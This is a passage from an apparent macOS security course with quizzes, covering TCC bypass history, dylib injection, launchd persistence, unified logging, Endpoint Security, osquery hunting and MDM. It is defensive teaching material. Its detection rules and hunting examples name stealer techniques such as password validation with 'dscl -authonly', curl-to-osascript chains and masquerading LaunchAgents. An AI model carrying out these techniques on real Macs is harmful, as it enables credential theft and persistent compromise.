**Fleet control.** On managed Macs, the Privacy Preferences Policy Control (PPPC) payload (`com.apple.TCC.configuration-profile-policy`) pre-approves services per app. Apple's [payload reference](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web) lets MDM allow Full Disk Access or Accessibility, but for Camera, Microphone and Screen Recording only to **deny**: those stay the user's decision.

> **warn:** Granting Full Disk Access to Terminal, an IDE or a remote-management agent is common, and it means anything running under that app can read Mail, Messages and every TCC-protected folder. Inventory which apps hold Full Disk Access across the fleet, and treat a new grant as an event worth reviewing (Endpoint Security reports `tcc_modify`).

**Quiz:** Malware running as the user tries to read `~/Documents/contracts.pdf`. Unix permissions allow it. What decides the outcome?
A. TCC: the malware's process needs the user's consent (or Full Disk Access) for Documents
B. Nothing: Unix permissions are final
C. SIP, because Documents is a system folder
D. Gatekeeper, because the file was downloaded

*Answer:* A. TCC: the malware's process needs the user's consent (or Full Disk Access) for Documents. Documents is TCC-protected on macOS 10.15 or later. The responsible app needs a stored allow for Documents or Full Disk Access; otherwise tccd denies or prompts.

**Quiz:** An MDM admin wants Zoom to use the camera without a prompt on every laptop. What does Apple's PPPC payload allow?
A. Only deny camera access; allowing it stays the user's choice
B. Allow camera for Zoom silently
C. Disable TCC for Zoom
D. Grant Full Disk Access instead

*Answer:* A. Only deny camera access; allowing it stays the user's choice. Apple's PPPC reference: Camera, Microphone and Screen Recording settings can only deny. The user still approves the prompt the first time.

## Lesson 8: Breaking TCC: $HOME poisoning, powerdir and XCSSET

A TCC bypass is any way for code to reach protected data or abilities without the consent the user would have been asked for. They are a well-studied bug class: MITRE tracks the technique as [T1548.006 TCC Manipulation](https://attack.mitre.org/techniques/T1548/006/). Three fixed bugs show the three classic angles: trick tccd into reading the wrong database, plant a database in a home directory you control, or borrow another app's permissions. We look at each mechanism next to Apple's fix, without exploit steps.

**1. CVE-2020-9934: trusting `$HOME`.** As Microsoft summarises it, the user's tccd built the path to its database by expanding `$HOME/Library/Application Support/com.apple.TCC/TCC.db`. `$HOME` is just an environment variable, and a user could change the one launchd passes to tccd. Point it at a folder you control, put your own TCC.db there with "allow" rows, and tccd would read your answers. Apple fixed it in [macOS Catalina 10.15.6](https://support.apple.com/en-us/HT211289) (15 July 2020), crediting Matt Shockley: "An issue existed in the handling of environment variables." Microsoft read the fix: tccd now asks for the home directory with `getpwuid()` on the real user ID. The bug and the fix fit in a few lines of Python:

```
import os, pwd

SUFFIX = "Library/Application Support/com.apple.TCC/TCC.db"

def db_path_vulnerable():
    # trusts an environment variable the caller controls
    return os.path.join(os.environ["HOME"], SUFFIX)

def db_path_fixed():
    # asks the user database for this uid's home directory
    return os.path.join(pwd.getpwuid(os.getuid()).pw_dir, SUFFIX)

fake = "/tmp/fakehome"
print("vulnerable:", db_path_vulnerable())
print("fixed uses fake home?", db_path_fixed().startswith(fake))

# $ HOME=/tmp/fakehome python3 tcc_path.py
# vulnerable: /tmp/fakehome/Library/Application Support/com.apple.TCC/TCC.db
# fixed uses fake home? False
```
*Real run: a model of the path logic only, not tccd's code. The fix stops trusting the caller's environment.*

**2. CVE-2021-30970 "powerdir": change the home directory itself.** Jonathan Bar Or of Microsoft asked whether the fix went deep enough: `getpwuid()` returns the home directory stored in the user's directory record, so what if that record changes? Changing it with `dscl` (the Directory Services command-line tool) needed a TCC permission, but Microsoft found that exporting the user's record with `dsexport`, editing it and importing it with `dsimport` avoided that check, and tccd would then load a planted database from the new home. Apple fixed it in [macOS Monterey 12.1](https://support.apple.com/en-us/HT212978) (13 December 2021): "A logic issue was addressed with improved state management."

**3. CVE-2021-30713, used by XCSSET: borrow a donor app.** Researchers at [Jamf](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/), a company that sells Apple device management and security software (Jamf Protect), found the XCSSET malware, which spread through infected Xcode projects, searching for installed apps that users commonly allow to record the screen (Zoom among them), then placing its own small ad hoc signed AppleScript app *inside* that app's bundle. TCC decided whose permissions applied from the bundle, so the nested app inherited the donor's Screen Recording grant. Apple fixed it in [macOS Big Sur 11.4](https://support.apple.com/en-us/HT212529) (24 May 2021), noting it "may have been actively exploited".

**Animation: XCSSET's donor-app trick (fixed in macOS 11.4)**
1. The user once allowed Zoom to record the screen. That decision is stored for Zoom's code identity.
2. The malware compiles a tiny AppleScript app and places it inside Zoom's bundle, signing it ad hoc.
3. When the nested app takes a screenshot, the vulnerable logic attributed it to the enclosing bundle and found Zoom's grant: no prompt.
4. The fix validates the code that is actually asking. Jamf's detection idea still works for hunting: an app inside another app's bundle whose signer differs from the parent.

**Defender's view across all three.**

- **Prevent**: patch promptly; TCC bugs are fixed in point releases, and Apple noted CVE-2021-30713 may have been actively exploited before its fix.
- **Detect**: Endpoint Security reports `tcc_modify` (permission changes) and Open Directory events such as `od_attribute_set` (changes to user records, the powerdir angle); alert on unexpected `dsimport`, on a `TCC.db` file written outside the two real locations, and on a nested `.app` whose Team ID differs from its parent bundle.
- **Respond**: list the apps holding Screen Recording, Accessibility and Full Disk Access on the affected Mac, compare against your PPPC baseline, and revoke grants nobody can explain.

> **key:** All three bugs answer the same question wrongly: *who is asking, and where are their rules?* Fixes moved from trusting caller-controlled inputs ($HOME, the directory record, the bundle path) to checking the code that is actually running.

**Quiz:** Apple's fix for CVE-2020-9934 replaced `$HOME` with `getpwuid()`. Why was that not the end of the story?
A. getpwuid() is slower
B. getpwuid() does not work as root
C. It still trusted the user's directory record, and powerdir found a way to change that record's home directory
D. It removed the user database

*Answer:* C. It still trusted the user's directory record, and powerdir found a way to change that record's home directory. The fix removed one attacker-controlled input (an environment variable) but kept a dependency on the stored home directory. Microsoft changed that via dsexport/dsimport, leading to CVE-2021-30970.

**Quiz:** Which hunting query best matches the XCSSET technique?
A. Apps signed with a Developer ID
B. Any AppleScript file
C. An application bundle found inside another application's bundle with a different signer
D. Apps with the quarantine attribute

*Answer:* C. An application bundle found inside another application's bundle with a different signer. Jamf's detection checks for an app bundled within another app and compares their signatures. Legitimate helpers inside a bundle are usually signed by the same team, so a mismatch is worth a look.

## Lesson 9: Hardened runtime, library validation and dylib injection

Code signing proves a file is unchanged on disk. It says nothing about what gets *added* to the process at run time. On macOS, the dynamic linker `dyld` loads shared libraries (`.dylib`) into every program, and it historically honoured environment variables such as `DYLD_INSERT_LIBRARIES`, which loads an extra library into the process before `main()`. MITRE tracks this abuse as T1574.006 (Dynamic Linker Hijacking).

Here is the problem made concrete on our own toy binary. The extra library only prints a line.

**Animation: One binary, two signatures, one environment variable**
1. A tiny library with a constructor: code that runs as soon as the library is loaded, before the program's main().
2. Plain ad hoc signed binary: dyld honours DYLD_INSERT_LIBRARIES, so foreign code runs inside the process with all of its permissions (including any TCC grants).
3. Re-sign the same binary with the hardened runtime option (-o runtime).
4. Now dyld ignores the variable. Same code, same environment, but the injected constructor never runs. Real output.

The **hardened runtime** is an opt-in set of protections chosen at signing time. Apple's [documentation](https://developer.apple.com/documentation/security/hardened-runtime) says it protects "the runtime integrity of your software by preventing certain classes of exploits, like code injection, dynamically linked library (DLL) hijacking, and process memory space tampering". `codesign`'s manual lists what `runtime` turns on: "runtime code signing enforcement, library validation, hard, kill, and debugging restrictions".

**Library validation** means the process may only load system libraries or libraries signed with the same Team ID as the main executable, so an attacker's dylib dropped next to the app is refused. Notarization requires the hardened runtime, so apps notarized under the current rules have it (Apple relaxes some rules for preexisting software).

**Exceptions are entitlements.** An app that truly needs a relaxed rule asks for it with a signed entitlement, for example:

- `com.apple.security.cs.allow-dyld-environment-variables`: honour DYLD variables again;
- `com.apple.security.cs.disable-library-validation`: load plug-ins from other developers;
- `com.apple.security.cs.allow-jit` and `allow-unsigned-executable-memory`: writable and executable memory;
- `com.apple.security.get-task-allow`: let debuggers attach (notarization rejects it).

Apple's documentation says to use only the entitlements "absolutely necessary". For a defender, each one is a hole you can inventory: an app with `disable-library-validation` and a Full Disk Access grant is a ready-made host for injected code.

```
% codesign -dvv "/Applications/Google Chrome.app" 2>&1 | grep flags
CodeDirectory v=20500 size=765 flags=0x12a00(kill,restrict,library-validation,runtime) ...
% codesign -d --entitlements - --xml "/Applications/Google Chrome.app" | plutil -p - | grep -c 'security\.cs\.'
0
```
*Real output. Chrome runs with the hardened runtime and library validation and requests none of the com.apple.security.cs exception entitlements.*

**Where the sandbox fits.** The prerequisite course showed the App Sandbox: entitlements that confine an app to its own container. The hardened runtime is different: it protects the process *from others* (injection, debugging, tampering), while the sandbox limits what the process itself may reach. Mac App Store apps must be sandboxed. The sandbox is driven by profiles: Apple's own daemons ship hundreds of them in `/System/Library/Sandbox/Profiles`, and `sandbox-exec`, the old command-line way to apply a custom profile, is marked DEPRECATED in its manual. Developer ID apps must be hardened to be notarized, but the sandbox is optional for them, so outside the App Store TCC is often the only thing between an app and your files.

**Limits.** Library validation compares Team IDs. If the attacker controls the vendor's build and signing (3CX, lesson 17), the malicious library carries the right Team ID and loads normally.

> **tip:** A quick fleet hunt: list apps whose entitlements contain `allow-dyld-environment-variables` or `disable-library-validation`, then check which of them also hold TCC grants. osquery's `signature` table exposes an `entitlements` column for exactly this (lesson 13).

**Quiz:** An attacker sets `DYLD_INSERT_LIBRARIES` in a LaunchAgent that starts a notarized app which holds Full Disk Access. Assuming no exception entitlements, what happens?
A. The library loads and inherits Full Disk Access
B. Gatekeeper blocks the LaunchAgent
C. SIP deletes the library
D. dyld ignores the variable because notarized apps run with the hardened runtime

*Answer:* D. dyld ignores the variable because notarized apps run with the hardened runtime. Notarization requires the hardened runtime, under which DYLD environment variables are ignored unless the app has the allow-dyld-environment-variables entitlement. That is exactly why that entitlement is worth inventorying.

**Quiz:** What does library validation compare when deciding whether a dylib may load?
A. The dylib's file name
B. Whether the dylib is notarized
C. Whether the dylib is a platform library or signed with the same Team ID as the main executable
D. The dylib's size

*Answer:* C. Whether the dylib is a platform library or signed with the same Team ID as the main executable. Per the codesign manual and Apple's signing guide: system libraries, or libraries carrying the same team identifier. A library signed by another developer, or ad hoc, is refused.

## Lesson 10: Persistence on macOS: launchd, login items and BTM

Malware that dies at reboot has to trick the user again. **Persistence** is how it comes back. On a Mac the most common way is to ask `launchd`, the process that starts everything else (process ID 1), to start it.

`launchd` reads **property lists** (plists, Apple's XML or binary key-value file format). The `launchd` manual lists where they live:

- `~/Library/LaunchAgents`: per-user agents provided by the user;
- `/Library/LaunchAgents`: per-user agents provided by the administrator;
- `/Library/LaunchDaemons`: system-wide daemons provided by the administrator;
- `/System/Library/LaunchAgents` and `/System/Library/LaunchDaemons`: Apple's, on the read-only system volume.

An **agent** runs in a user's login session (it can show UI and reach that user's files); a **daemon** runs system-wide, usually as root, with no user logged in. ATT&CK: [T1543.001](https://attack.mitre.org/techniques/T1543/001/) Launch Agent and [T1543.004](https://attack.mitre.org/techniques/T1543/004/) Launch Daemon.

```
% plutil -p fixtures/LaunchAgents/com.example.backup.plist
{
  "Label" => "com.example.backup"
  "ProgramArguments" => [
    0 => "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
    1 => "--version"
  ]
  "StartInterval" => 3600
}
% plutil -lint fixtures/LaunchAgents/*.plist
fixtures/LaunchAgents/com.apple.updater.plist: OK
fixtures/LaunchAgents/com.example.backup.plist: OK
```
*Real output on two plists written to a scratch fixtures folder. They were never loaded with launchctl.*

The keys that matter when triaging, from `man launchd.plist`:

- `Label`: required, "uniquely identifies the job". Attackers pick names like `com.apple.*` or `com.google.keystone.*` to blend in.
- `Program` / `ProgramArguments`: what runs. The first thing to check: where is that file, and who signed it?
- `RunAtLoad`: start when loaded (at login for agents). The manual says it "should be avoided" for boot performance, but almost every third-party agent sets it, so on its own it tells you nothing.
- `KeepAlive`: restart it whenever it exits.
- `StartInterval`, `WatchPaths`: run on a timer or when a path changes.

**Animation: What runs at login, and where defenders look**
1. launchd loads jobs from three writable folders. The user folder needs no admin rights at all, which is why commodity stealers favour it.
2. Since macOS 13, Background Task Management tracks login items, launch agents and launch daemons as they are added.
3. The user gets a notification and sees the item under System Settings, General, Login Items; managed Macs can pre-approve known items by Team ID.
4. Security tools receive btm_launch_item_add from Endpoint Security, so a new agent is an event, not something found weeks later.

**Background Task Management (BTM).** Apple's [deployment guide](https://support.apple.com/guide/deployment/manage-login-items-background-tasks-mac-depdca572563/web) explains that from macOS 13 a framework "is used to create transparency to the user when you configure login items, launch agents, and launch daemons". Admins can pre-approve items with a Managed Login Items payload, matching by bundle ID, Team ID or launchd `Label`. `sfltool dumpbtm` prints every registered item (it asks for an administrator password), and the log subsystem `com.apple.backgroundtaskmanagement` records changes. ATT&CK [T1547.015](https://attack.mitre.org/techniques/T1547/015/) covers login items, and since macOS 13 apps can also register agents from inside their own bundle with the Service Management framework: those never appear in the three folders, but Background Task Management still records them, so treat `sfltool dumpbtm` and the btm events as the complete list.

**Real examples.** Microsoft's May 2026 analysis of macOS ClickFix campaigns (fake fix instructions that get users to paste a command into Terminal themselves; lesson 16) found stealers writing a LaunchAgent named `com.google.keystone.agent.plist` (a name imitating Google's updater), random `com.<value>.plist` agents, and `/Library/LaunchDaemons/com.finder.helper.plist`. Mandiant, the incident response and threat intelligence firm now part of Google Cloud, found the attackers behind 3CX kept their backdoor on 3CX's macOS build server using Launch Daemons.

```
import plistlib, subprocess, sys, pathlib

def signer(path):
    out = subprocess.run(["codesign", "-dvv", path], capture_output=True, text=True).stderr
    if "Signature=adhoc" in out:
        return "adhoc"
    for line in out.splitlines():
        if line.startswith("Authority="):
            return line.split("=", 1)[1]          # first Authority = leaf cert
    return "unsigned"

for plist in sorted(pathlib.Path(sys.argv[1]).glob("*.plist")):
    job = plistlib.loads(plist.read_bytes())
    prog = job.get("Program") or job.get("ProgramArguments", [""])[0]
    who = signer(prog)
    flags = []
    if job["Label"].startswith("com.apple.") and who not in ("Software Signing", "macOS Software Signing"):
        flags.append("apple-label-not-apple-signed")
    if "/." in prog or prog.startswith(("/tmp/", "/private/tmp/", "/Users/Shared/")):
        flags.append("odd-location")
    if who in ("adhoc", "unsigned"):
        flags.append(who)
    if pathlib.Path(prog).name in ("sh", "bash", "zsh", "osascript", "python3"):
        flags.append("interpreter")               # payload is in the arguments
    if job.get("RunAtLoad") and job.get("KeepAlive"):
        flags.append("always-on")
    print(f"{plist.name}: signer={who!r} flags={flags or 'none'}")

# $ python3 hunt_agents.py fixtures/LaunchAgents
# com.apple.updater.plist: signer='adhoc' flags=['apple-label-not-apple-signed', 'odd-location', 'adhoc', 'always-on']
# com.example.backup.plist: signer='Developer ID Application: Google LLC (EQHXZ8M8AV)' flags=none
```
*Real run on the fixtures: a fake com.apple.updater pointing at an ad hoc binary in a hidden folder, and a benign job. Point it at a copy of real folders during an investigation.*

> **warn:** Look beyond launchd: Microsoft's Shrootless research showed `~/.zshenv` runs for every zsh, including under `sudo`. Shell startup files, login items and browser extensions are all persistence. A new agent is cheap for the attacker; your job is to make it loud.

**Quiz:** A stealer has no admin password. Which persistence location is it most likely to use?
A. ~/Library/LaunchAgents
B. /Library/LaunchDaemons
C. /System/Library/LaunchAgents
D. /usr/libexec

*Answer:* A. ~/Library/LaunchAgents. The per-user LaunchAgents folder is writable by the user. /Library needs admin rights, and /System and /usr are on the sealed, SIP-protected system volume.

**Quiz:** A plist in `~/Library/LaunchAgents` has Label `com.apple.softwareupdate.helper` and runs `/Users/Shared/.svc/helper`, signed ad hoc. Which finding is the strongest single signal?
A. An Apple-looking label whose program is not Apple-signed and lives in a hidden shared folder
B. RunAtLoad is set
C. The file is a binary plist
D. The job has a Label

*Answer:* A. An Apple-looking label whose program is not Apple-signed and lives in a hidden shared folder. Apple's own agents live on the system volume and are Apple-signed. A com.apple label on an ad hoc binary in a hidden folder is masquerading, the pattern Microsoft documented with com.google.keystone.

## Lesson 11: Unified logging: reading what the Mac recorded

On Linux you learned to read text logs in `/var/log` and the journal. macOS replaced most of that with the **unified logging system**. Apple's [logging documentation](https://developer.apple.com/documentation/os/logging) says it is available from macOS 10.12, "supersedes the Apple System Logger (ASL) and Syslog APIs", and "centralizes the storage of log data in memory and on disk, rather than writing that data to a text-based log file". You read it with the Console app or the `log` command-line tool.

Each message carries a **subsystem** (usually a reverse-DNS name like `com.apple.backgroundtaskmanagement`), a **category**, a process, and a **level**: debug, info, default, error or fault. Debug and info messages are by default kept only in memory, so collect early.

Here is the whole loop on our own program: write three messages with `os_log`, then query them. Note the `%{public}s` modifier.

```
#include <os/log.h>
int main(int argc, char **argv) {
    os_log_t log = os_log_create("dev.example.lab", "auth");
    const char *user = argc > 1 ? argv[1] : "nobody";   /* built at run time */
    os_log(log, "login ok for %{public}s", user);
    os_log(log, "login ok for %s", user);           /* no modifier */
    os_log_error(log, "3 failed attempts for %{public}s", user);
    return 0;
}
% clang -o logdemo logdemo.c && ./logdemo ana
% /usr/bin/log show --last 1m --style compact --predicate 'subsystem == "dev.example.lab"'
2026-11-23 08:16:53.852 Df logdemo[30800:100e1a87] [dev.example.lab:auth] login ok for ana
2026-11-23 08:16:53.852 Df logdemo[30800:100e1a87] [dev.example.lab:auth] login ok for <private>
2026-11-23 08:16:53.852 E  logdemo[30800:100e1a87] [dev.example.lab:auth] 3 failed attempts for ana
```
*Real run. Df is a default-level message, E an error. In zsh, log is a shell builtin, so call /usr/bin/log.*

The second line says `<private>`. Apple's documentation explains the rule: by default the system "doesn't redact integer, floating-point and Boolean values, but it does redact the contents of dynamic strings and complex dynamic objects". Developers opt values in with `%{public}`. For investigators this is the biggest surprise in Mac logs: user names, paths and URLs are often missing from the very lines you need. Endpoint Security (next lesson) fills that gap.

**Animation: From os_log call to the analyst's query**
1. A process logs a message tagged with subsystem, category and level.
2. Lower levels live in memory and roll over quickly; default and above are written to the on-disk store. Simplified: retention varies with volume and settings.
3. Analysts filter with predicates (subsystem, process, eventMessage CONTAINS ...). osquery exposes the same data as a table.
4. For incident response, log collect writes a .logarchive you can copy off the Mac and query later with log show --archive.

**Predicates worth knowing.** Apple's deployment guide itself suggests `subsystem == "com.apple.backgroundtaskmanagement"` for login item changes. Endpoint Security events can be written into the log with `eslogger --oslog` (default subsystem `com.apple.eslogger`), which turns the log into a basic EDR feed on a lab Mac.

**Evidence handling.** `log collect --output case.logarchive` (needs admin) captures the store into one bundle for the timeline. The `log` tool also has an `erase` command; attackers clearing logs is ATT&CK T1685.006 (Clear Linux or Mac System Logs, formerly T1070.002), so ship logs off the Mac and alert on gaps.

> **warn:** Do not expect an attacker's password prompt, curl URL or file path to show up in plain text in the unified log. Default privacy redaction hides many dynamic strings. Plan on Endpoint Security or EDR telemetry for process command lines, and use the unified log for subsystem state changes.

**Quiz:** Your query returns `opened <private>` where you hoped to see a file path. Why?
A. The log was tampered with
B. The path was too long
C. Dynamic strings are redacted by default unless the developer marked them public
D. The message was at debug level

*Answer:* C. Dynamic strings are redacted by default unless the developer marked them public. Apple's documentation: the unified log redacts dynamic strings and objects by default; developers opt in with %{public}. Integers and Booleans are not redacted.

**Quiz:** You are called to a Mac two days after suspicious activity. Which log data is most likely gone already?
A. Info and debug messages, which are kept in memory by default
B. Fault messages
C. Error messages
D. All messages older than one hour

*Answer:* A. Info and debug messages, which are kept in memory by default. Debug and info messages are by default not persisted, so they roll over quickly. Default, error and fault messages reach the persistent store, which is why log collect early matters.

## Lesson 12: Endpoint Security: the API every Mac EDR is built on

Every serious Mac security product (EDR, application allowlisting, data loss prevention) is now built on one Apple API. Apple's [documentation](https://developer.apple.com/documentation/endpointsecurity) describes **Endpoint Security (ES)** as "a C API for monitoring system events for potentially malicious activity", used from a **system extension** (code that runs in user space but is installed and protected by the OS). Clients either **authorize** pending events or receive **notifications** of events that already happened.

It replaced kernel extensions (kexts). Apple's [kernel page](https://support.apple.com/guide/security/securely-extending-the-kernel-sec8e454101b/web) is blunt: "Kexts are no longer recommended for macOS", and on Apple silicon loading one requires booting to recovery and lowering the Mac to Reduced Security. Security agents should use ES instead. On Windows, EDR sensors rely on kernel callbacks; ES is the Mac equivalent.

**Animation: An AUTH event: an allowlisting tool decides whether a binary may run**
1. The user runs a program. The kernel pauses the exec and sends ES_EVENT_TYPE_AUTH_EXEC to every subscribed client.
2. The client reads the event: path, cdhash, signing ID, Team ID, parent process. It checks its rules.
3. Lockdown policy: deny. The kernel refuses the exec; the client's own app can tell the user why. A NOTIFY client would only have recorded it.
4. Every AUTH message has a deadline. Miss it and, per Apple's header, the client is killed by default, so clients must answer fast and can cache results.

**AUTH vs NOTIFY.** AUTH events (`ES_EVENT_TYPE_AUTH_EXEC`, `AUTH_OPEN`, ...) pause the operation until the client answers allow or deny; NOTIFY events report what happened. The SDK header documents a per-message `deadline`: "If a client fails to respond to auth events prior to the deadline, the client will be killed." Results can be cached, and "a cache hit leads to no AUTH event being produced". To create a client at all, the app needs the `com.apple.developer.endpoint-security.client` entitlement, which developers must request from Apple, and users or MDM must approve the extension and grant Full Disk Access.

**What it sees.** Apple ships `eslogger`, which prints ES notify events as JSON. Its manual says it must run as root with Full Disk Access for the responsible process and supports no AUTH events. Listing the event names needs neither:

```
% eslogger --list-events | wc -l
     104
% eslogger --list-events | grep -E '^(exec|gatekeeper|xp_|btm|tcc|login|sudo|su$|od_create_user|profile|screensharing)'
btm_launch_item_add
btm_launch_item_remove
exec
gatekeeper_user_override
login_login
login_logout
od_create_user
profile_add
profile_remove
screensharing_attach
screensharing_detach
su
sudo
tcc_modify
xp_malware_detected
xp_malware_remediated
```
*Real output on macOS 26.7.1. Capturing events (sudo eslogger exec ...) needs root and Full Disk Access.*

Those names map straight onto this course: `exec` gives full command lines and the parent process; `gatekeeper_user_override` (lesson 3); `xp_malware_detected` (lesson 5); `tcc_modify` and `od_*` events (lesson 8); `btm_launch_item_add` (lesson 10); `profile_add` (lesson 14). The `eslogger` manual also warns its JSON "is NOT API" and may change, so production tools use the C API.

**Santa**, a binary and file access authorization system originally from Google and now maintained by North Pole Security ([northpolesec/santa](https://github.com/northpolesec/santa); Google's repository says it stopped maintaining Santa in 2025), is a good example of an AUTH client (its README says it is named Santa because it keeps track of binaries that are naughty or nice). In MONITOR mode it allows everything not explicitly blocked and logs every launch; in LOCKDOWN mode only allowlisted binaries run. Rules can match a binary's SHA-256 hash, a CDHash, a certificate, a Team ID or a signing ID.

> **key:** Endpoint Security is to a Mac what kernel callbacks plus ETW (Event Tracing for Windows) are to Windows: the one place a security product can see every exec, file open, login and permission change, and block some of them. It has no network-connection events, so Mac EDRs pair it with a Network Extension content filter that sees each connection and the process behind it. When choosing a Mac EDR, ask which ES events it subscribes to and which it uses in AUTH mode.

**Quiz:** A vendor wants to block unknown binaries before they run. Which ES design fits?
A. Subscribe to NOTIFY_EXEC and kill the process afterwards
B. Use eslogger with --oslog
C. Load a kernel extension
D. Subscribe to AUTH_EXEC and answer allow or deny within the deadline

*Answer:* D. Subscribe to AUTH_EXEC and answer allow or deny within the deadline. Only AUTH events pause the operation for a decision. NOTIFY arrives after the fact; eslogger supports no AUTH events; kexts are deprecated and need Reduced Security on Apple silicon.

**Quiz:** An ES client takes too long to answer an AUTH_EXEC event. What does Apple's header say happens by default?
A. The exec is denied
B. The client is killed
C. The event is retried
D. Nothing; the exec waits forever

*Answer:* B. The client is killed. The deadline field documentation: a client that fails to respond before the deadline is killed (the default deadline-miss mode). That is why clients cache results and keep AUTH handlers fast.

## Lesson 13: Hunting across a fleet: osquery tables and detection logic

One Mac you can inspect by hand. Five thousand you query. **osquery**, an open source project that describes itself as "a SQL powered operating system instrumentation, monitoring, and analytics framework", turns OS state into tables you query with SQL. Its macOS tables map neatly onto this course; the column lists below come from the table definitions in [osquery's source](https://github.com/osquery/osquery/tree/master/specs/darwin):

- `launchd`: every LaunchAgent and LaunchDaemon plist in the default paths, not agents registered from inside an app bundle (`label`, `program`, `program_arguments`, `run_at_load`, `keep_alive`);
- `signature`: code signing status for a path (`signed`, `identifier`, `team_identifier`, `authority`, `entitlements`);
- `es_process_events`: process executions from Endpoint Security (`path`, `cmdline`, `parent`, `signing_id`, ...);
- `sip_config`, `gatekeeper`, `xprotect_entries`: control state;
- `unified_log`: the unified log, filtered with a `predicate`.

Two detections from earlier lessons, written as SQL and run in `sqlite3` against stand-in tables with the same column names and toy rows (paths and names invented, patterned on Microsoft's 2026 report). In osquery the same queries run against live data.

The first finds persistence whose program has no Developer ID identity. The second finds a password check (`dscl . -authonly`, which Microsoft observed stealers using to validate a stolen password) and shows who launched it.

```
-- 1. launchd jobs whose program is unsigned or has no Team ID
SELECT l.label, s.signed, s.team_identifier AS team
FROM launchd l
JOIN signature s ON s.path = COALESCE(NULLIF(l.program,''),
     substr(l.program_arguments, 1, instr(l.program_arguments || ' ', ' ') - 1))
WHERE l.path NOT LIKE '/System/%' AND l.path NOT LIKE '/Library/Apple/%'
  AND (s.signed = 0 OR s.team_identifier = '');

label                      signed  team
-------------------------  ------  ----
com.google.keystone.agent  1
com.finder.helper          0

-- 2. dscl -authonly with parent and grandparent
SELECT c.pid, p.path AS parent, g.path AS grandparent, c.cmdline
FROM es_process_events c
LEFT JOIN es_process_events p ON p.pid = c.parent
LEFT JOIN es_process_events g ON g.pid = p.parent
WHERE c.path = '/usr/bin/dscl' AND c.cmdline LIKE '%-authonly%';

pid  parent   grandparent         cmdline
---  -------  ------------------  -------------------------
510  /bin/sh  /usr/bin/osascript  dscl . -authonly ana ****
```
*Real sqlite3 output on toy rows. Apple's own jobs are filtered out by path, because Apple platform binaries have no Team ID either. The real Google updater is signed with Google's Team ID; a keystone label with an empty Team ID is the masquerade from lesson 10.*

**Animation: Which data source sees which technique (simplified)**
1. 1 means the source records that step directly. Simplified model: real coverage depends on configuration, and exec only shows a command line, not intent.
2. Process execution events (with full command lines and parents) cover the most steps of a stealer: curl, osascript, dscl, security, zip.
3. Persistence shows up three ways: the exec that wrote it, the BTM event when it registers, and osquery's launchd table on the next scan.
4. Some steps have exactly one witness: a TCC permission change only appears as tcc_modify. Lose that event source and the step is invisible.

**Detection ideas that come straight from public reports** (each one is a starting point to tune against your own baseline, not a finished rule):

- Terminal or a shell whose ancestry starts at a browser or chat app, followed within seconds by `curl` and `osascript` or `bash` (Microsoft's ClickFix guidance: "flag unusual sequences of macOS utilities (curl, Base64, Gunzip, osascript, and dscl)").
- `dscl . -authonly` run by anything other than your admin tooling.
- New `launchd` jobs or BTM items whose program has no Team ID, or a `com.apple.*` label on a non-Apple binary.
- A nested `.app` whose Team ID differs from its parent bundle (XCSSET, lesson 8).
- Any `gatekeeper_user_override` or `tcc_modify` granting Full Disk Access, Accessibility or Screen Recording.
- A Team ID from a vendor advisory (3CX's was `33CF4654HL`, lesson 17) appearing in `signature`.

> **warn:** Mac fleets are full of developers who run curl, shells and unsigned tools all day. Rules that fire on "osascript ran" drown a SOC. Anchor detections on combinations and ancestry (browser to Terminal to curl to osascript to dscl) and on things legitimate tools rarely do (validating a user's password from a script).

**Quiz:** Your EDR shows `/usr/bin/dscl . -authonly ana` whose grandparent is `osascript`, launched from Terminal two seconds after a paste. What is the best reading?
A. Routine directory lookup
B. Likely a script validating a password the user just typed into a fake prompt: escalate
C. A macOS update
D. Harmless because dscl is Apple-signed

*Answer:* B. Likely a script validating a password the user just typed into a fake prompt: escalate. Microsoft observed stealers validating captured passwords with dscl -authonly. Apple-signed tools used in an attacker's sequence are living-off-the-land (abusing tools already on the system); the ancestry is what makes it suspicious.

**Quiz:** Which osquery table would you join to `launchd` to find persistence items without a Developer ID?
A. sip_config
B. unified_log
C. gatekeeper
D. signature

*Answer:* D. signature. signature returns signed, identifier, team_identifier and authority for a path, so joining on the job's program shows who, if anyone, signed it.

## Lesson 14: Managing a Mac fleet: MDM, profiles and declarative management

Everything so far was one Mac. Companies run thousands, and the controls only help if they are on, configured the same way and provably so. That is **device management**. Apple's [introduction](https://support.apple.com/guide/deployment/intro-to-device-management-depc0aadd3fe/web) describes a device management service as one that lets IT "securely and remotely configure devices by sending configurations, profiles, and commands", including updating software, monitoring compliance, and remotely wiping or locking devices. It is usually called **MDM** (mobile device management), for Macs as well as phones.

A tiny example: a new laptop is shipped straight to an employee. When they turn it on and connect to Wi-Fi, it already knows it belongs to the company, enrols itself, turns on FileVault, installs the EDR system extension and approves it, and the employee never sees an admin password.

**Animation: Zero-touch setup with Automated Device Enrollment**
1. The organisation bought the Mac; its serial number is assigned to the company's MDM server in Apple Business (or Apple School Manager).
2. At first boot Setup Assistant asks Apple whether this device belongs to an organisation and gets the MDM enrollment details.
3. The Mac enrols. MDM can hold it in Setup Assistant until critical configuration is applied, and can prevent the user removing management later.
4. Optionally the user signs in at the company identity provider (IdP, the single sign-on service); Platform SSO can create the local account from it.
5. From now on the Mac reports status and receives new policy. With Prevent unenrollment set, the user cannot remove management.

**Enrollment matters for security.** Apple's [Automated Device Enrollment page](https://support.apple.com/guide/deployment/automated-device-enrollment-management-dep73069dd57/web) lists options only organisation-owned, supervised devices get: *Prevent unenrollment* ("this prevents unenrollment from System Settings as well as from the profiles command-line tool"), *Hold device in Setup Assistant* until critical configuration or apps are installed, a minimum OS version enforced during enrollment (macOS 14 or later), and *Enforce FileVault* during setup with the recovery key escrowed to the service. A user-enrolled personal Mac gets far less control, by design.

**Configuration profiles** are signed plists of **payloads**, each managing one area. The ones a security team touches most:

- **Privacy Preferences Policy Control** (lesson 7): pre-approve TCC services for the EDR and IT agents.
- **System Extensions**: allow the EDR's Endpoint Security extension by Team ID so users are not asked.
- **Managed Login Items** (lesson 10): pre-approve your own agents so new unknown items stand out.
- **FileVault**, **Firewall**, **Software Update** and restrictions such as disallowing the Gatekeeper override.

```
% profiles status -type enrollment
Enrolled via DEP: No
MDM enrollment: No
```
